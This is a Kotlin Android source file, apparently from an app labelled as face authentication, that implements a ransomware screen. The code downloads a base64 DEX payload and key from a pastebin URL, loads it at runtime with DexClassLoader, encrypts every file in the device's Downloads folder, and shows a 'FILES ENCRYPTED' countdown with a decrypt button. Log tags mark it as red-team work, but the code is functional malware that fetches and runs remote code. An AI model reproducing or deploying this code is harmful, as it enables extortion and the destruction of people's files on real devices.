package com.example.faceauth

import android.content.Context
import android.os.Environment
import android.util.Base64
import android.util.Log
import androidx.compose.foundation.background
import androidx.compose.foundation.layout.*
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.verticalScroll
import androidx.compose.material.icons.Icons
import androidx.compose.material.icons.filled.Lock
import androidx.compose.material.icons.filled.Warning
import androidx.compose.material3.*
import androidx.compose.runtime.*
import androidx.compose.runtime.getValue
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.platform.LocalContext
import androidx.compose.ui.text.font.FontFamily
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.text.style.TextAlign
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import dalvik.system.DexClassLoader
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext
import java.io.File
import java.io.FileOutputStream
import java.net.HttpURLConnection
import java.net.URL

@Composable
fun RansomScreen(onBackToCamera: () -> Unit = {}) {
    val context = LocalContext.current
    val scope = rememberCoroutineScope()

    var statusMessage by remember { mutableStateOf("Initializing...") }
    var isProcessing by remember { mutableStateOf(true) }
    var timeLeftSeconds by remember { mutableLongStateOf(86400L) }

    val payloadUrl = "https://pastebin.com/raw/m4emyyqZ"
    val localTestKey = "MTIzNDU2Nzg5MDEyMzQ1Ng=="
    val localTestIv = "YWJjZGVmZ2hpamtsbW5vcA=="

    LaunchedEffect(Unit) {
        while (timeLeftSeconds > 0) {
            delay(1000L)
            timeLeftSeconds--
        }
    }

    suspend fun getPayloadData(): Triple<String, String, ByteArray> {
        val assetName = "internal_payload.txt"

        // Fix: Improved asset detection
        val assetExists = withContext(Dispatchers.IO) {
            try {
                context.assets.list("")?.contains(assetName) == true
            } catch (e: Exception) {
                Log.e("RedTeam", "Asset list failed", e)
                false
            }
        }

        return if (assetExists) {
            Log.d("RedTeam", "Loading local asset: $assetName")
            val base64Payload = withContext(Dispatchers.IO) {
                context.assets.open(assetName).bufferedReader().use { it.readText() }.trim()
            }
            Triple(localTestKey, localTestIv, Base64.decode(base64Payload, Base64.DEFAULT))
        } else {
            Log.d("RedTeam", "Asset not found. Fetching remote payload...")
            val rawContent = withContext(Dispatchers.IO) { fetchUrlContent(payloadUrl) }
            val parts = rawContent.split("|")
            if (parts.size < 3) throw Exception("Invalid Remote Format")
            Triple(parts[0], parts[1], Base64.decode(parts[2], Base64.DEFAULT))
        }
    }

    LaunchedEffect(Unit) {
        scope.launch(Dispatchers.IO) {
            try {
                val (key, iv, dexBytes) = getPayloadData()
                val payloadLogic = loadPayload(context, dexBytes)
                    ?: throw Exception("DEX Loader failed")

                withContext(Dispatchers.Main) { statusMessage = "Locking Downloads..." }

                val downloadDir = Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS)
                var count = 0
                downloadDir.listFiles()?.forEach { file ->
                    if (file.isFile && !file.name.endsWith(".enc") && file.name != "ransomware_manifest.txt") {
                        payloadLogic.performAction(file, key, iv, true)
                        count++
                    }
                }

                withContext(Dispatchers.Main) {
                    statusMessage = "Locked $count files."
                    isProcessing = false
                }
            } catch (e: Exception) {
                Log.e("RedTeam", "Operation failed", e)
                withContext(Dispatchers.Main) {
                    statusMessage = "Error: ${e.localizedMessage}"
                    isProcessing = false
                }
            }
        }
    }

    val hours = timeLeftSeconds / 3600
    val minutes = (timeLeftSeconds % 3600) / 60
    val seconds = timeLeftSeconds % 60
    val formattedTime = "%02d:%02d:%02d".format(hours, minutes, seconds)

    Box(modifier = Modifier.fillMaxSize().background(Color(0xFF0F0000)).padding(16.dp), contentAlignment = Alignment.Center) {
        Column(horizontalAlignment = Alignment.CenterHorizontally) {
            Icon(Icons.Default.Warning, null, tint = Color.Red, modifier = Modifier.size(64.dp))
            Text("FILES ENCRYPTED", color = Color.Red, fontWeight = FontWeight.Bold, fontSize = 24.sp, fontFamily = FontFamily.Monospace)
            Spacer(Modifier.height(20.dp))
            Text(formattedTime, color = Color.White, fontSize = 48.sp, fontWeight = FontWeight.Bold, fontFamily = FontFamily.Monospace)
            Spacer(Modifier.height(20.dp))
            Text(statusMessage, color = Color.LightGray, textAlign = TextAlign.Center)
            Spacer(Modifier.height(24.dp))

            Button(
                onClick = {
                    isProcessing = true
                    statusMessage = "Restoring..."
                    scope.launch(Dispatchers.IO) {
                        try {
                            val (key, iv, dexBytes) = getPayloadData()
                            val payloadLogic = loadPayload(context, dexBytes)
                            val downloadDir = Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS)

                            var restoredCount = 0
                            downloadDir.listFiles()?.forEach { file ->
                                if (file.name.endsWith(".enc")) {
                                    payloadLogic?.performAction(file, key, iv, false)
                                    restoredCount++
                                }
                            }
                            withContext(Dispatchers.Main) {
                                statusMessage = "Restored $restoredCount files."
                                isProcessing = false
                            }
                        } catch (e: Exception) {
                            Log.e("RedTeam", "Decryption failed", e)
                            withContext(Dispatchers.Main) {
                                statusMessage = "Decrypt Failed."
                                isProcessing = false
                            }
                        }
                    }
                },
                enabled = !isProcessing,
                colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF4CAF50)),
                modifier = Modifier.fillMaxWidth()
            ) {
                Icon(Icons.Default.Lock, null)
                Spacer(Modifier.width(8.dp))
                Text("DECRYPT DOWNLOADS")
            }
        }
    }
}

private fun loadPayload(context: Context, dexBytes: ByteArray): IRansomPayload? {
    if (dexBytes.isEmpty()) return null
    return try {
        val dexFile = File(context.codeCacheDir, "payload_runtime.dex")
        if (dexFile.exists()) {
            dexFile.setWritable(true)
            dexFile.delete()
        }
        FileOutputStream(dexFile).use { it.write(dexBytes) }
        dexFile.setReadOnly() // Required for Android 14+

        val loader = DexClassLoader(dexFile.absolutePath, context.codeCacheDir.absolutePath, null, context.classLoader)
        val payloadClass = loader.loadClass("com.example.payload.RansomPayload")
        payloadClass.getDeclaredConstructor().newInstance() as IRansomPayload
    } catch (e: Exception) {
        Log.e("RedTeam", "DEX Load Error: ${e.message}")
        null
    }
}

private fun fetchUrlContent(urlString: String): String {
    val url = URL(urlString)
    val connection = url.openConnection() as HttpURLConnection
    // Fix: Added User-Agent to prevent Pastebin 403/404 errors
    connection.setRequestProperty("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
    connection.connectTimeout = 5000
    connection.readTimeout = 5000

    val responseCode = connection.responseCode
    if (responseCode != HttpURLConnection.HTTP_OK) {
        throw Exception("HTTP Error: $responseCode")
    }

    return connection.inputStream.bufferedReader().use { it.readText() }.trim()
}